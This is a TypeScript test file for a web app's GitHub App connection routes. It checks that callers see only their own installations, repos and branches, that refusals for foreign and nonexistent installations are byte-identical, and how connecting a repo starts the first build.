/**
 * Phase 3c-1 Task 4 — GitHub App discovery routes (`GET
 * /settings/github/installations`, `GET /settings/github/installations/:id/repos`) and the
 * connect/disconnect routes (`PUT`/`DELETE /projects/:id/repo`). Follows
 * `access/__tests__/user-routes.test.ts`'s pattern: fresh `InMemoryStorage` +
 * `createApp` per test, a local `signInAs` minting a cookie via
 * `signSessionId`, `loadConfig({...})` as the config factory.
 */
import { generateKeyPairSync } from "node:crypto"
import { join } from "node:path"
import express from "express"
import request from "supertest"
import { beforeEach, describe, expect, it, vi } from "vitest"
import { InMemoryStorage } from "../../shared/storage/in-memory-storage"
import { createApp } from "../../__tests__/test-app"
import { loadConfig } from "../../config"
import type { AssetStore } from "../../shared/assets/types"
import { generateMachineToken } from "../../auth/machine-token"
import { signSessionId } from "../../auth/session-cookie"
import { createFakeGitHubAppClient } from "../../shared/github/fake-github-app-client"
import { createSwappableApp } from "../../__tests__/swappable-app"
import { tmpViewerDataDir } from "../../__tests__/test-config"
import type { Installation, Repo } from "../../shared/github/types"
import type { MachineTokenScope, User, UserInstallationEntry } from "../../shared/storage/types"
import { testGithubRuntime } from "../../__tests__/test-github-runtime"
import { upsertTestUser } from "../../__tests__/user-fixtures"
import type { InstanceRole } from "../../shared/storage/types"
import type { Drafts } from "../../drafts/service"
import { createBuildQueue, type BuildQueue } from "../../builds/build-queue"

const nullAssets: AssetStore = {
  async put() {},
  async get() {
    return null
  },
  async deleteBuild() {},
}

function authedConfig() {
  return loadConfig({
    VIEWER_ADMIN_TOKEN: "secret",
    VIEWER_GITHUB_CLIENT_ID: "client-id",
    VIEWER_GITHUB_CLIENT_SECRET: "client-secret",
    VIEWER_SESSION_SECRET: "sesh-secret",
    VIEWER_PUBLIC_URL: "http://localhost:3100",
    VIEWER_DATA_DIR: tmpViewerDataDir(),
  })
}

const adminAuth = { Authorization: "Bearer secret" }

const INSTALLATION: Installation = { id: 42, accountLogin: "acme", htmlUrl: "https://github.com/settings/installations/42" }
/**
 * A SECOND installation the App genuinely has, belonging to someone else.
 * Phase 3c-1b's whole point: a signed-in caller who cannot see this one must
 * not learn it exists, must not see `globex/secret` in any list, and must
 * not be able to attach it — and the refusal must be indistinguishable from
 * `OTHER_APP_INSTALLATION_ID` below, which exists nowhere at all.
 */
const FOREIGN_INSTALLATION: Installation = { id: 77, accountLogin: "globex", htmlUrl: "https://github.com/settings/installations/77" }
const OTHER_APP_INSTALLATION_ID = 999 // never present in `installations` below — the "forged id" case
const REPO: Repo = {
  id: 1,
  owner: "acme",
  name: "widget",
  fullName: "acme/widget",
  private: false,
  defaultBranch: "main",
}
const FOREIGN_REPO: Repo = {
  id: 2,
  owner: "globex",
  name: "secret",
  fullName: "globex/secret",
  private: true,
  defaultBranch: "main",
}

const VALID_REPO_BODY = {
  installationId: INSTALLATION.id,
  owner: REPO.owner,
  name: REPO.name,
  branch: "main",
  installCommand: "npm ci",
  buildCommand: "npm run build",
  outputDir: "dist",
}

describe("GitHub connect/disconnect API (Phase 3c-1 Task 4)", () => {
  let storage: InMemoryStorage
  let app: express.Express
  const config = authedConfig()

  /**
   * ONE stable app object for this whole file. Every `request()` below
   * receives it, so `supertest-reuse` opens a single server here instead of
   * one per constructed app — this file was the suite's largest source of
   * ephemeral-port churn at 81 servers per run. See `__tests__/swappable-app.ts`.
   *
   * Safe to share because no test in this file uses two apps at once: the
   * tests that request against `app` (the no-githubApp build) never call
   * `appWithGithub()`, and every test that does call it uses only what it
   * returns. `beforeEach` reinstalls the plain app before each test, so the
   * two never bleed across.
   */
  const stable = createSwappableApp()

  beforeEach(() => {
    storage = new InMemoryStorage()
    stable.use(createApp({ storage, assets: nullAssets, config, bridgeScript: "// bridge", github: testGithubRuntime() }))
    app = stable.app
  })

  /**
   * Seeds a user + live session in `storage`, returns a `Cookie` header
   * value for it.
   *
   * Phase 3c-1b: also records the GitHub App installations that user can
   * see, AND (security audit B4) the repos WITHIN each installation that
   * user can personally reach — exactly as the real OAuth callback does.
   * Without it a caller is authorized for NOTHING, which is the whole
   * point of the change: `PUT /projects/:id/repo` filters the
   * installation's repo list through the caller's own `repoFullNames`
   * (`filterReposForCaller`), so a caller with no entry for a repo can
   * never connect it even though the installation itself grants it.
   *
   * The default (one entry for `INSTALLATION`, carrying `REPO.fullName`)
   * makes every pre-B4 test read as "a caller who legitimately has this
   * installation and this repo"; passing an explicit list — `[]`, an entry
   * for `FOREIGN_INSTALLATION`, or an entry missing the repo the test is
   * about to try to connect — is how the cross-user tests below build a
   * caller who cannot.
   */
  async function signInAs(
    email: string,
    installations: UserInstallationEntry[] = [
      { installationId: INSTALLATION.id, repoFullNames: [REPO.fullName] },
    ],
    role: InstanceRole = "editor",
  ) {
    const user = await upsertTestUser(storage, {
      provider: "github",
      providerUserId: email,
      email,
      displayName: email,
      avatarUrl: "",
      role,
    })
    await storage.setUserInstallations(user.id, installations, new Date().toISOString())
    const session = await storage.createSession({
      userId: user.id,
      expiresAt: new Date(Date.now() + 60_000).toISOString(),
    })
    const cookie = `viewer_session=${signSessionId(config.sessionSecret, session.id)}`
    return { user, cookie }
  }

  /** Mints a live machine token directly in storage and returns its bearer header value. */
  async function patFor(user: User, scopes: MachineTokenScope[]): Promise<string> {
    const gen = generateMachineToken()
    await storage.createMachineToken({
      id: gen.id,
      userId: user.id,
      name: "seeded",
      scopes,
      tokenHash: gen.tokenHash,
      expiresAt: null,
    })
    return `Bearer ${gen.token}`
  }

  function appWithGithub(
    filesByRepo?: Record<string, string | null>,
    buildQueue?: BuildQueue,
    drafts?: Drafts,
  ) {
    const githubApp = createFakeGitHubAppClient({
      installations: [INSTALLATION, FOREIGN_INSTALLATION],
      reposByInstallation: {
        [INSTALLATION.id]: [REPO],
        [FOREIGN_INSTALLATION.id]: [FOREIGN_REPO],
      },
      branchesByRepo: {
        [REPO.fullName]: ["main", "feat/new-nav"],
        [FOREIGN_REPO.fullName]: ["main", "globex-secret-branch"],
      },
      ...(filesByRepo ? { filesByRepo } : {}),
    })
    // Installed into the same stable object `beforeEach` uses, and returned as
    // that object — so the 35 tests calling this share one server rather than
    // opening one apiece (and `expectRejected` below calls it up to 4x per test).
    // The fake client is INJECTED into the runtime now — `config.githubApp`
    // no longer decides whether the connect routes answer, the live
    // `github.appClient` does (see `github-runtime.ts`), so an override is
    // the only way to turn them on without real credentials.
    stable.use(
      createApp({
        storage,
        assets: nullAssets,
        config,
        bridgeScript: "// bridge",
        github: testGithubRuntime({
          overrides: { appClient: githubApp, ...(buildQueue ? { buildQueue } : {}) },
        }),
        ...(drafts ? { drafts } : {}),
      }),
    )
    return stable.app
  }

  /** `.desde/config.json` at the repo the VALID_REPO_BODY connects. */
  const CONFIG_KEY = "acme/widget:.desde/config.json"

  describe("GET /settings/github/installations — unconfigured App", () => {
    it("200s with configured:false and an empty list — never a 500, never signed-in-gated", async () => {
      const res = await request(app).get("/api/v1/settings/github/installations").expect(200)
      expect(res.body).toEqual({ configured: false, appSlug: null, installations: [] })
    })

    it("also 200s configured:false for a signed-in caller — the flag, not auth state, tells this story", async () => {
      const { cookie } = await signInAs("someone@x.com")
      const res = await request(app).get("/api/v1/settings/github/installations").set("Cookie", cookie).expect(200)
      expect(res.body).toEqual({ configured: false, appSlug: null, installations: [] })
    })
  })

  /**
   * `appSlug` and the installations in the same response describe the SAME
   * App, and the handler reads them at different times — the client up front,
   * the slug when it builds the body, two awaits later. The runtime's fields
   * are mutable by design (`github-runtime.ts`), so a reload landing in
   * between would pair the NEW App's slug with the OLD client's data, and the
   * UI would send the user to install an App that has nothing to do with the
   * list it is showing.
   *
   * Reproduced by reloading the runtime from INSIDE a storage call the
   * handler awaits, which is the only place a reload can realistically land
   * mid-request.
   */
  it("pairs appSlug with the client that produced the data, even if a reload lands mid-request", async () => {
    const { privateKey } = generateKeyPairSync("rsa", {
      modulusLength: 2048,
      privateKeyEncoding: { type: "pkcs8", format: "pem" },
      publicKeyEncoding: { type: "spki", format: "pem" },
    })
    function configWithSlug(slug: string) {
      return loadConfig({
        VIEWER_SESSION_SECRET: "sesh-secret",
        VIEWER_PUBLIC_URL: "http://localhost:3100",
        VIEWER_GITHUB_APP_ID: "111",
        VIEWER_GITHUB_APP_PRIVATE_KEY: privateKey as string,
        VIEWER_GITHUB_APP_SLUG: slug,
        VIEWER_DATA_DIR: tmpViewerDataDir(),
      })
    }
    const before = configWithSlug("app-before")
    const reloadStorage = new InMemoryStorage()
    const githubApp = createFakeGitHubAppClient({
      installations: [INSTALLATION],
      reposByInstallation: { [INSTALLATION.id]: [REPO] },
    })
    // The client is an override, so it is the SAME object before and after —
    // isolating the slug as the only thing the reload moves.
    const runtime = testGithubRuntime({ config: before, overrides: { appClient: githubApp } })

    const user = await upsertTestUser(reloadStorage, {
      provider: "github",
      providerUserId: "reload@x.com",
      email: "reload@x.com",
      displayName: "R",
      avatarUrl: "",
    })
    await reloadStorage.setUserInstallations(
      user.id,
      [{ installationId: INSTALLATION.id, repoFullNames: [REPO.fullName] }],
      new Date().toISOString(),
    )
    const session = await reloadStorage.createSession({
      userId: user.id,
      expiresAt: new Date(Date.now() + 60_000).toISOString(),
    })
    const cookie = `viewer_session=${signSessionId(before.sessionSecret, session.id)}`

    // The reload fires from inside an await the handler is already sitting on.
    const realGet = reloadStorage.getUserInstallations.bind(reloadStorage)
    reloadStorage.getUserInstallations = async (userId: string) => {
      runtime.reload(configWithSlug("app-after"))
      return realGet(userId)
    }

    stable.use(
      createApp({
        storage: reloadStorage,
        assets: nullAssets,
        config: before,
        bridgeScript: "// bridge",
        github: runtime,
      }),
    )
    const res = await request(stable.app)
      .get("/api/v1/settings/github/installations")
      .set("Cookie", cookie)
      .expect(200)

    // The reload definitely happened...
    expect(runtime.config.githubApp?.slug).toBe("app-after")
    // ...and this response still describes the App it started with.
    expect(res.body.appSlug).toBe("app-before")
    expect(res.body.installations).toEqual([INSTALLATION])
  })

  describe("GET /settings/github/installations/:id/repos — unconfigured App", () => {
    it("200s with configured:false and an empty list", async () => {
      const res = await request(app).get(`/api/v1/settings/github/installations/${INSTALLATION.id}/repos`).expect(200)
      expect(res.body).toEqual({ configured: false, repos: [] })
    })
  })

  describe("GET /settings/github/installations — configured", () => {
    it("401s a signed-out caller", async () => {
      await request(appWithGithub()).get("/api/v1/settings/github/installations").expect(401)
    })

    it("200s a signed-in (cookie) caller with the installations THAT CALLER can see", async () => {
      const built = appWithGithub()
      const { cookie } = await signInAs("someone@x.com")
      const res = await request(built).get("/api/v1/settings/github/installations").set("Cookie", cookie).expect(200)
      expect(res.body).toMatchObject({
        configured: true,
        appSlug: null,
        installations: [INSTALLATION],
        installationsStale: false,
      })
      expect(typeof res.body.installationsSyncedAt).toBe("string")
    })

    it("200s a caller authenticated with a (read-scoped) PAT — a PAT counts as signed in here, unlike /tokens", async () => {
      const built = appWithGithub()
      const { user } = await signInAs("ci@x.com")
      const bearer = await patFor(user, ["read"])
      const res = await request(built)
        .get("/api/v1/settings/github/installations")
        .set("Authorization", bearer)
        .expect(200)
      expect(res.body.configured).toBe(true)
    })

    it("the bare admin bearer (no cookie) does not count as signed in — 401", async () => {
      await request(appWithGithub()).get("/api/v1/settings/github/installations").set(adminAuth).expect(401)
    })
  })

  /**
   * Phase 3c-1b. Before this, `GET /settings/github/installations` returned
   * `listInstallations()` verbatim — the App's ENTIRE inventory — so any
   * GitHub account able to sign in could read every installation and every
   * private repo name the App could reach.
   */
  describe("GET /settings/github/installations — filtered to the caller (Phase 3c-1b)", () => {
    it("omits an installation the caller cannot see, even though the App has it", async () => {
      const built = appWithGithub()
      const { cookie } = await signInAs("acme-person@x.com", [
        { installationId: INSTALLATION.id, repoFullNames: [REPO.fullName] },
      ])
      const res = await request(built).get("/api/v1/settings/github/installations").set("Cookie", cookie).expect(200)
      expect(res.body.installations).toEqual([INSTALLATION])
      expect(res.body.installations).not.toContainEqual(FOREIGN_INSTALLATION)
    })

    it("gives a caller with a captured-but-empty set an empty list that is NOT flagged stale", async () => {
      const built = appWithGithub()
      const { cookie } = await signInAs("nobody@x.com", [])
      const res = await request(built).get("/api/v1/settings/github/installations").set("Cookie", cookie).expect(200)
      expect(res.body.installations).toEqual([])
      // "We asked GitHub, you have none" — the UI should say "install the
      // App", not "sign in again".
      expect(res.body.installationsStale).toBe(false)
    })

    it("flags a caller with NO captured set as stale and authorizes nothing (the pre-3c-1b upgrade case)", async () => {
      const built = appWithGithub()
      // A user row + session with no installation capture — exactly the
      // state of anyone signed in before this phase shipped.
      const user = await upsertTestUser(storage, {
        provider: "github",
        providerUserId: "legacy@x.com",
        email: "legacy@x.com",
        displayName: "Legacy",
        avatarUrl: "",
      })
      const session = await storage.createSession({
        userId: user.id,
        expiresAt: new Date(Date.now() + 60_000).toISOString(),
      })
      const cookie = `viewer_session=${signSessionId(config.sessionSecret, session.id)}`

      const res = await request(built).get("/api/v1/settings/github/installations").set("Cookie", cookie).expect(200)
      expect(res.body.installations).toEqual([])
      expect(res.body.installationsStale).toBe(true)
      expect(res.body.installationsSyncedAt).toBeNull()
    })

    it("filters a PAT caller by ITS OWNING USER's set, not by the App's inventory", async () => {
      const built = appWithGithub()
      const { user } = await signInAs("ci@x.com", [
        { installationId: FOREIGN_INSTALLATION.id, repoFullNames: [FOREIGN_REPO.fullName] },
      ])
      const bearer = await patFor(user, ["read"])
      const res = await request(built)
        .get("/api/v1/settings/github/installations")
        .set("Authorization", bearer)
        .expect(200)
      expect(res.body.installations).toEqual([FOREIGN_INSTALLATION])
    })
  })

  describe("GET /settings/github/installations/:id/repos/:owner/:name/branches", () => {
    const branchesPath = (installationId: number, owner: string, name: string) =>
      `/api/v1/settings/github/installations/${installationId}/repos/${owner}/${name}/branches`

    it("401s a signed-out caller", async () => {
      await request(appWithGithub()).get(branchesPath(INSTALLATION.id, REPO.owner, REPO.name)).expect(401)
    })

    it("400s a non-numeric installation id", async () => {
      const built = appWithGithub()
      const { cookie } = await signInAs("someone@x.com")
      await request(built)
        .get(`/api/v1/settings/github/installations/not-a-number/repos/${REPO.owner}/${REPO.name}/branches`)
        .set("Cookie", cookie)
        .expect(400)
    })

    it("200s the branch names for a repo the caller can see", async () => {
      const built = appWithGithub()
      const { cookie } = await signInAs("someone@x.com")
      const res = await request(built)
        .get(branchesPath(INSTALLATION.id, REPO.owner, REPO.name))
        .set("Cookie", cookie)
        .expect(200)
      expect(res.body).toEqual({ configured: true, branches: ["main", "feat/new-nav"] })
    })

    /**
     * The check that `callerCanSeeInstallation` alone does not make. The
     * caller legitimately sees INSTALLATION, and names a repo that is not in
     * it. Without the membership test this would answer branch names for a
     * repo they have no relationship to, and for a public repo GitHub would
     * happily supply them.
     */
    it("404s a repo that is not in the installation, even for a caller who can see it", async () => {
      const built = appWithGithub()
      const { cookie } = await signInAs("acme-person@x.com", [
        { installationId: INSTALLATION.id, repoFullNames: [REPO.fullName] },
      ])
      const res = await request(built)
        .get(branchesPath(INSTALLATION.id, FOREIGN_REPO.owner, FOREIGN_REPO.name))
        .set("Cookie", cookie)
        .expect(404)
      expect(res.body).toEqual({ error: "Repository not found" })
      expect(res.text).not.toContain("globex-secret-branch")
    })

    /**
     * The two refusals must be indistinguishable, for the same reason the
     * repos route's are: otherwise this is an existence oracle, one probe at
     * a time, over both installations AND repo names.
     */
    it("404s a foreign installation BYTE-IDENTICALLY to one that exists nowhere", async () => {
      const built = appWithGithub()
      const { cookie } = await signInAs("acme-person2@x.com", [
        { installationId: INSTALLATION.id, repoFullNames: [REPO.fullName] },
      ])

      const foreign = await request(built)
        .get(branchesPath(FOREIGN_INSTALLATION.id, FOREIGN_REPO.owner, FOREIGN_REPO.name))
        .set("Cookie", cookie)
      const nonexistent = await request(built)
        .get(branchesPath(OTHER_APP_INSTALLATION_ID, REPO.owner, REPO.name))
        .set("Cookie", cookie)

      expect(foreign.status).toBe(404)
      expect(foreign.status).toBe(nonexistent.status)
      expect(foreign.body).toEqual(nonexistent.body)
      expect(foreign.text).toBe(nonexistent.text)
    })
  })

  describe("GET /settings/github/installations/:id/repos — configured", () => {
    it("401s a signed-out caller", async () => {
      await request(appWithGithub()).get(`/api/v1/settings/github/installations/${INSTALLATION.id}/repos`).expect(401)
    })

    it("400s a non-numeric installation id", async () => {
      const built = appWithGithub()
      const { cookie } = await signInAs("someone@x.com")
      await request(built).get("/api/v1/settings/github/installations/not-a-number/repos").set("Cookie", cookie).expect(400)
    })

    it("404s an installation id the App doesn't have — same shape for any unknown id", async () => {
      const built = appWithGithub()
      const { cookie } = await signInAs("someone@x.com")
      const res = await request(built)
        .get(`/api/v1/settings/github/installations/${OTHER_APP_INSTALLATION_ID}/repos`)
        .set("Cookie", cookie)
        .expect(404)
      expect(res.body).toEqual({ error: "Installation not found" })
    })

    it("200s the repos for an installation the caller can see", async () => {
      const built = appWithGithub()
      const { cookie } = await signInAs("someone@x.com")
      const res = await request(built)
        .get(`/api/v1/settings/github/installations/${INSTALLATION.id}/repos`)
        .set("Cookie", cookie)
        .expect(200)
      expect(res.body).toEqual({ configured: true, repos: [REPO] })
    })

    it("lists only the repos this caller can reach on GitHub, the same rule the connect step uses", async () => {
      const built = appWithGithub()
      const { cookie } = await signInAs("no-repos@x.com", [{ installationId: INSTALLATION.id, repoFullNames: [] }])
      const res = await request(built)
        .get(`/api/v1/settings/github/installations/${INSTALLATION.id}/repos`)
        .set("Cookie", cookie)
        .expect(200)
      expect(res.body).toEqual({ configured: true, repos: [] })
    })

    /**
     * THE test this phase exists for. A user who cannot see an installation
     * must not be able to read its repos, and the refusal must be
     * byte-identical (status AND body) to the refusal for an installation
     * that exists nowhere — otherwise the endpoint is an existence oracle
     * over the App's whole inventory, one probe at a time.
     */
    it("404s an installation the caller cannot see, BYTE-IDENTICALLY to one that doesn't exist at all", async () => {
      const built = appWithGithub()
      const { cookie } = await signInAs("acme-person@x.com", [
        { installationId: INSTALLATION.id, repoFullNames: [REPO.fullName] },
      ])

      const foreign = await request(built)
        .get(`/api/v1/settings/github/installations/${FOREIGN_INSTALLATION.id}/repos`)
        .set("Cookie", cookie)
      const nonexistent = await request(built)
        .get(`/api/v1/settings/github/installations/${OTHER_APP_INSTALLATION_ID}/repos`)
        .set("Cookie", cookie)

      expect(foreign.status).toBe(404)
      expect(foreign.status).toBe(nonexistent.status)
      expect(foreign.body).toEqual(nonexistent.body)
      expect(foreign.text).toBe(nonexistent.text)
      // And nothing about the foreign installation's private repo leaked.
      expect(foreign.text).not.toContain(FOREIGN_REPO.name)
    })

    it("404s every installation for a caller whose set was never captured", async () => {
      const built = appWithGithub()
      const user = await upsertTestUser(storage, {
        provider: "github",
        providerUserId: "legacy2@x.com",
        email: "legacy2@x.com",
        displayName: "Legacy",
        avatarUrl: "",
      })
      const session = await storage.createSession({
        userId: user.id,
        expiresAt: new Date(Date.now() + 60_000).toISOString(),
      })
      const cookie = `viewer_session=${signSessionId(config.sessionSecret, session.id)}`

      await request(built)
        .get(`/api/v1/settings/github/installations/${INSTALLATION.id}/repos`)
        .set("Cookie", cookie)
        .expect(404)
    })
  })

  describe("PUT /projects/:id/repo", () => {
    let slugCounter = 0
    async function seedOwnedProject() {
      // A unique slug per call — several tests in this file call this
      // helper more than once against the SAME `storage` instance (e.g.
      // `expectRejected` invoked several times per `it`), and
      // `createProject` 409s on a repeated slug.
      const project = await storage.createProject({ slug: `acme-proto-${slugCounter++}`, name: "Acme Proto" })
      const { user: owner, cookie: ownerCookie } = await signInAs(`owner-${project.slug}@x.com`)
      await storage.addProjectMember({ projectId: project.id, userId: owner.id })
      return { project, owner, ownerCookie }
    }

    // ---------------------------------------------------------------
    // Embedded-identity adoption at connect time (design spec C3)
    // ---------------------------------------------------------------

    it("adopts the identity the repo already carries", async () => {
      const { project, ownerCookie } = await seedOwnedProject()
      const built = appWithGithub({
        [CONFIG_KEY]: JSON.stringify({
          version: 2,
          project: { id: "emb-1", name: "Acme Widget", slug: "acme-widget" },
        }),
      })
      const res = await request(built)
        .put(`/api/v1/projects/${project.id}/repo`)
        .set("Cookie", ownerCookie)
        .send(VALID_REPO_BODY)
        .expect(200)
      expect(res.body.embeddedId).toBe("emb-1")
      expect(res.body.identityConflict).toBeUndefined()
    })

    it("connects fine when the repo has NO config — the common case, not an error", async () => {
      const { project, ownerCookie } = await seedOwnedProject()
      const res = await request(appWithGithub())
        .put(`/api/v1/projects/${project.id}/repo`)
        .set("Cookie", ownerCookie)
        .send(VALID_REPO_BODY)
        .expect(200)
      expect(res.body.embeddedId).toBeNull()
    })

    it("connects fine when the config is malformed JSON", async () => {
      const { project, ownerCookie } = await seedOwnedProject()
      const built = appWithGithub({ [CONFIG_KEY]: "{ not json" })
      const res = await request(built)
        .put(`/api/v1/projects/${project.id}/repo`)
        .set("Cookie", ownerCookie)
        .send(VALID_REPO_BODY)
        .expect(200)
      expect(res.body.embeddedId).toBeNull()
    })

    it("connects fine when the contents read THROWS", async () => {
      // Network / 5xx / no contents permission must not fail a connect that
      // has otherwise fully succeeded.
      const { project, ownerCookie } = await seedOwnedProject()
      const built = appWithGithub({ [CONFIG_KEY]: null })
      const res = await request(built)
        .put(`/api/v1/projects/${project.id}/repo`)
        .set("Cookie", ownerCookie)
        .send(VALID_REPO_BODY)
        .expect(200)
      expect(res.body.embeddedId).toBeNull()
    })

    it("reports identityConflict without failing the connect when another project owns the id", async () => {
      const other = await storage.createProject({ slug: "other-proj", name: "Other" })
      await storage.setProjectEmbeddedId(other.id, "emb-1")

      const { project, ownerCookie } = await seedOwnedProject()
      const built = appWithGithub({
        [CONFIG_KEY]: JSON.stringify({
          version: 2,
          project: { id: "emb-1", name: "Acme Widget", slug: "acme-widget" },
        }),
      })
      const res = await request(built)
        .put(`/api/v1/projects/${project.id}/repo`)
        .set("Cookie", ownerCookie)
        .send(VALID_REPO_BODY)
        .expect(200)
      // The repo IS legitimately connected; which project id owns it is a
      // separate question only the user can settle.
      expect(res.body.embeddedId).toBeNull()
      expect(res.body.identityConflict).toEqual({
        embeddedId: "emb-1",
        conflictWith: other.id,
      })
    })

    // ---------------------------------------------------------------
    // The first connect starts the first build (Mo, 2026-09-10)
    // ---------------------------------------------------------------
    //
    // Before this, a connect only saved settings. The Deploy button lives on
    // the review screen, and the review screen needs a finished build, so a
    // prototype connected from the Add dialog had no way to its first build.

    describe("first build", () => {
      /** A real queue whose runner never finishes, so the build stays `building`. */
      function hangingQueue(): BuildQueue {
        return createBuildQueue({
          storage,
          emailConfigured: () => false,
          assets: nullAssets,
          checkoutsRoot: join(tmpViewerDataDir(), "checkouts"),
          runner: { run: () => new Promise<never>(() => {}) },
        })
      }

      it("starts a build on the first connect and reports it", async () => {
        const { project, owner, ownerCookie } = await seedOwnedProject()
        const res = await request(appWithGithub(undefined, hangingQueue()))
          .put(`/api/v1/projects/${project.id}/repo`)
          .set("Cookie", ownerCookie)
          .send(VALID_REPO_BODY)
          .expect(200)
        const builds = await storage.listBuilds(project.id)
        expect(builds).toHaveLength(1)
        expect(builds[0]!.status).toBe("building")
        expect(builds[0]!.startedByUserId).toBe(owner.id)
        expect(res.body.build).toEqual({ buildId: builds[0]!.id })
      })

      it("starts nothing when a repository was already connected", async () => {
        const { project, ownerCookie } = await seedOwnedProject()
        const built = appWithGithub(undefined, hangingQueue())
        await request(built)
          .put(`/api/v1/projects/${project.id}/repo`)
          .set("Cookie", ownerCookie)
          .send(VALID_REPO_BODY)
          .expect(200)
        // A settings save, not a connect.
        const res = await request(built)
          .put(`/api/v1/projects/${project.id}/repo`)
          .set("Cookie", ownerCookie)
          .send({ ...VALID_REPO_BODY, buildCommand: "npm run build:prod" })
          .expect(200)
        expect(res.body.build).toBeUndefined()
        expect(await storage.listBuilds(project.id)).toHaveLength(1)
      })

      it("builds the main branch of a project that had an uploaded build, which stays until that is done", async () => {
        const { project, ownerCookie } = await seedOwnedProject()
        const uploaded = await storage.createBuild({ projectId: project.id, status: "deployed" })
        await storage.activateBuild(project.id, uploaded.id)
        await request(appWithGithub(undefined, hangingQueue()))
          .put(`/api/v1/projects/${project.id}/repo`)
          .set("Cookie", ownerCookie)
          .send(VALID_REPO_BODY)
          .expect(200)
        expect((await storage.listBuilds(project.id)).map((d) => d.branch)).toEqual(["main", null])
        expect((await storage.getProject(project.id))?.activeBuildId).toBe(uploaded.id)
      })

      it("waits its turn when the server is busy, instead of never being built", async () => {
        const { project, ownerCookie } = await seedOwnedProject()
        const queue = hangingQueue()
        for (const branch of ["a", "b"]) {
          const { project: busy } = await seedOwnedProject()
          await storage.setProjectRepoConfig(busy.id, { ...VALID_REPO_BODY, defaultBranch: "main" })
          await queue.start(busy.id, { commitSha: null, startedByUserId: null, branch })
        }
        const res = await request(appWithGithub(undefined, queue))
          .put(`/api/v1/projects/${project.id}/repo`)
          .set("Cookie", ownerCookie)
          .send(VALID_REPO_BODY)
          .expect(200)
        expect(res.body.build).toEqual({ waiting: true })
        expect(queue.pendingCommits(project.id)).toEqual(new Map([["main", null]]))
      })

      it("looks at the repo's branches, so later pushes to them can be told apart", async () => {
        const { project, ownerCookie } = await seedOwnedProject()
        const refresh = vi.fn(async () => undefined)
        const repoChanged = vi.fn(async () => undefined)
        await request(appWithGithub(undefined, hangingQueue(), { refresh, repoChanged } as unknown as Drafts))
          .put(`/api/v1/projects/${project.id}/repo`)
          .set("Cookie", ownerCookie)
          .send(VALID_REPO_BODY)
          .expect(200)
        expect(refresh.mock.calls).toEqual([[expect.objectContaining({ id: project.id, repoConfig: expect.anything() }), true]])
        expect(repoChanged.mock.calls).toEqual([[project.id]])
      })

      /** A project connected to `main`, with these branches built. */
      async function connectedWith(...branches: string[]) {
        const { project, ownerCookie } = await seedOwnedProject()
        await storage.setProjectRepoConfig(project.id, { ...VALID_REPO_BODY, defaultBranch: "main" })
        const built: Record<string, string> = {}
        for (const branch of branches) {
          const d = await storage.createBuild({ projectId: project.id, branch, status: "deployed" })
          await storage.activateBuild(project.id, d.id)
          built[branch] = d.id
        }
        const save = (body: object) =>
          request(appWithGithub(undefined, hangingQueue()))
            .put(`/api/v1/projects/${project.id}/repo`)
            .set("Cookie", ownerCookie)
            .send({ ...VALID_REPO_BODY, ...body })
            .expect(200)
        return { project, built, save }
      }

      it("choosing another main branch opens that branch's build at once", async () => {
        const { project, built, save } = await connectedWith("main", "develop")
        const res = await save({ branch: "develop" })
        expect(res.body.activeBuildId).toBe(built.develop)
        expect((await storage.getProject(project.id))?.activeBuildId).toBe(built.develop)
        expect(res.body.build).toBeUndefined()
      })

      it("choosing a main branch that was never built builds it", async () => {
        const { project, built, save } = await connectedWith("main")
        await save({ branch: "develop" })
        expect((await storage.listBuilds(project.id))[0]).toMatchObject({ branch: "develop", status: "building" })
        expect((await storage.getProject(project.id))?.activeBuildId).toBe(built.main)
      })

      it("connecting forgets the branches of the repo before it, and keeps what the project opens", async () => {
        const { project, built, save } = await connectedWith("main", "feature")
        const { id: commentId } = await storage.createComment(project.id, {
          position: { anchorSelector: "h1", page: "/" },
          body: "On feature",
          author: { uid: "user:1", displayName: "Ada", photoURL: "", email: "ada@example.com" },
          branch: "feature",
        })
        await storage.clearProjectRepoConfig(project.id)
        await save({})
        expect(await storage.listProjectBranches(project.id)).toEqual([])
        // Nobody can open the old branch any more, so its comments go to the main one.
        expect(await storage.getComment(commentId)).toMatchObject({ branch: "feature", isBranchDeleted: true })
        expect((await storage.getProject(project.id))?.activeBuildId).toBe(built.main)
        expect((await storage.listBuilds(project.id))[0]).toMatchObject({ branch: "main", status: "building" })
      })

      it("saving a repo that got a new name keeps its branches, with the old name in the form or the new one", async () => {
        for (const name of ["before", REPO.name]) {
          const { project, built, save } = await connectedWith("main", "feature")
          await storage.setProjectRepoConfig(project.id, { ...VALID_REPO_BODY, defaultBranch: "main", repoId: REPO.id, name: "before" })
          const res = await save({ name, buildCommand: "make" })
          expect(res.body.repoConfig).toMatchObject({ repoId: REPO.id, name: REPO.name, buildCommand: "make", formerNames: [`${REPO.owner}/before`.toLowerCase()] })
          expect((await storage.listProjectBranches(project.id)).map((b) => b.activeBuildId).sort()).toEqual(Object.values(built).sort())
        }
      })

      it("connects another repo that has the old name now, when somebody picks it", async () => {
        const { project, save } = await connectedWith("main", "feature")
        const renamed = { ...VALID_REPO_BODY, defaultBranch: "main", repoId: 99 }
        await storage.setProjectRepoConfig(project.id, renamed)
        await storage.followRepo(project.id, renamed, { id: 99, owner: REPO.owner, name: "renamed" })
        const res = await save({})
        expect(res.body.repoConfig).toMatchObject({ repoId: REPO.id, name: REPO.name })
        expect(res.body.repoConfig.formerNames).toBeUndefined()
        expect(await storage.listProjectBranches(project.id)).toEqual([])
      })

      it("says to sign in again when the project's own repo isn't among the repos saved for this person", async () => {
        const { project, owner, ownerCookie } = await seedOwnedProject()
        const put = () => request(appWithGithub()).put(`/api/v1/projects/${project.id}/repo`).set("Cookie", ownerCookie).send(VALID_REPO_BODY).expect(400)
        await storage.setUserInstallations(owner.id, [{ installationId: INSTALLATION.id, repoFullNames: [`${REPO.owner}/before`] }], new Date().toISOString())
        expect((await put()).body.error).toBe("Repository not found in that installation")
        await storage.setProjectRepoConfig(project.id, { ...VALID_REPO_BODY, defaultBranch: "main", repoId: REPO.id })
        expect((await put()).body.error).toBe("Sign in with GitHub again to change this. The repository may have a new name.")
      })

      it("keeps the connect when builds are not enabled, and says why nothing built", async () => {
        const { project, ownerCookie } = await seedOwnedProject()
        const res = await request(appWithGithub())
          .put(`/api/v1/projects/${project.id}/repo`)
          .set("Cookie", ownerCookie)
          .send(VALID_REPO_BODY)
          .expect(200)
        expect(res.body.repoConfig).not.toBeNull()
        expect(res.body.build).toEqual({ error: "Builds are not set up on this server" })
        expect(await storage.listBuilds(project.id)).toHaveLength(0)
      })

